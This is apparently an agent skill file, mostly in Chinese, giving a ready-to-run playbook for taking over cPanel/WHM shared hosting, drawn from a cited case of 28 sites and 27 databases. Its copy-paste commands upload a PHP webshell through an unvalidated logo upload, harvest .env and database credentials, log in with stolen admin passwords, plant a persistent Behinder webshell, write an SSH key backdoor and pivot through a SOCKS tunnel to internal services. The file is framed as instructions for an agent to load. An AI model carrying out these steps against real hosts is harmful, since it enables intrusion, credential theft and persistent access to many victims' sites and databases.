---
name: cpanel-shared-host-takeover
aliases: ["cpanel虚机怎么提权", "共享主机跨账号进后台", "虚拟主机上传后拿整台"]
description: "Use when a cPanel/WHM shared host: upload RCE → account radius → .env/DB → hidden SSH."
---

# cPanel 共享主机接管链（单洞大半径）

**适用**: cPanel/WHM 共享虚拟主机——单账号洞 → 同机多站/多库半径。
来源: 2026-10 skyline/hunterjungle 案（28 站 / 27 库）。

## 指纹

- 端口: 2082/2083（cPanel）· 2086/2087（WHM）· 2095/2096（Webmail）· 21（Pure-FTPd）· 5666（NRPE）
- **SSH 可能不在 22**（案中在 21098）——top2000 会漏；从内部 `ss` 发现
- 同 IP 顶级域 = 共享主机判定；`uid=10xx` 类虚拟账户

## 链（八步）

1. httpx 多站指纹 → 找**上传/解析组合**（案中: FoxQR `QrController.php` logo 零校验 + `/uploads/` 目录列举 + PHP 解析）
2. `/uploads/` 列举先查**历史 webshell**（长期可打点信号）
3. 上传注意 **「响应 500 但文件先落盘」** 判据（以文件系统事实为准，勿被状态码骗）
4. RCE → 读同账号全部站源码 → `.env`/配置（明文 DB 凭据 + APP_KEY + 管理员口令）
5. `127.0.0.1:3306` 本账号**全库枚举**（SHOW DATABASES 实测）
6. 明文管理员口令**实测登录**业务系统（302→/home 判据）
7. 持久化: 冰蝎马（AES-128-CBC）同点投递
8. SSH 发现 → 写公钥 → `ssh -N -D` SOCKS（**jailshell 只禁交互 shell，端口转发不受影响**）→ 打外网不可见服务（WHM 2086 / cPanel 2077/2079 / Go 高端口 / Memcached）

## 可直接复制跑的命令

```bash
# 1) 面识别（SSH 未必在 22，案中在 21098）
nmap -Pn -p 2082,2083,2086,2087,2095,2096,21,22,21098 --open <ip>
curl -sk -o /dev/null -w 'cpanel=%{http_code} -> %{redirect_url}\n' https://<ip>:2083/
curl -sk -o /dev/null -w 'whm=%{http_code}\n' https://<ip>:2087/

# 2) 上传面 + 目录列举（列举开 = 可打点信号）
for h in $(cat hosts.txt); do
  curl -sk -o /dev/null -w "$h uploads=%{http_code}\n" "https://$h/uploads/"
done

# 3) 上传（「响应 500 但文件先落盘」——以文件系统事实为准，不要被状态码骗）
curl -sk -X POST "https://<host>/qr/logo" -F 'file=@p.php' -F 'id=1'
curl -sk "https://<host>/uploads/p.php?cmd=id"

# 4) 落地后读同账号全部站源码（在家目录内，别越 uid 边界）
find /home/<user>/ -maxdepth 4 \( -name '.env' -o -name 'config.php' -o -name 'wp-config.php' \) 2>/dev/null

# 5) 本账号全库枚举（127.0.0.1:3306，SHOW DATABASES 实测）
mysql -h 127.0.0.1 -u <dbuser> -p'<dbpass>' -e 'SHOW DATABASES;'

# 6) 明文管理员口令实测登录（302 -> /home 才算成立）
curl -sk -i -X POST "https://<bizhost>/login" -d 'user=admin&pass=<plain>' | head -12

# 7) SSH 端口发现（在 shell 内看监听，别只扫 top2000）
ss -tlnp 2>/dev/null | grep -E ':(22|21098|[0-9]{4,5})\b'

# 8) 写公钥 + SOCKS（jailshell 只禁交互 shell，端口转发照走）
mkdir -p ~/.ssh && echo '<pubkey>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
ssh -N -D 1080 -p <port> <user>@<ip>
# proxychains4 -q curl -sk https://127.0.0.1:2087/     # WHM
# proxychains4 -q nmap -Pn -sT -p 2077,2079,11211 127.0.0.1
```

## 纪律与事故预防

- `.user.ini` 缓存（5 分钟）→ 语法错误整站 500: `php -l` 先验 + base64 传源码再启用
- 清理: 我方文件全删 + **他人 webshell 原样保留**（勿代清理）+ 业务可用性回归
- 「端口分布过于一致」= 透明代理层，勿计存活

## When to reuse

- 案例: `domains/web-attack/case-lessons/skyline-cpanel-28site-chain.md` · `cyberpanel-source-ssh-chain.md`
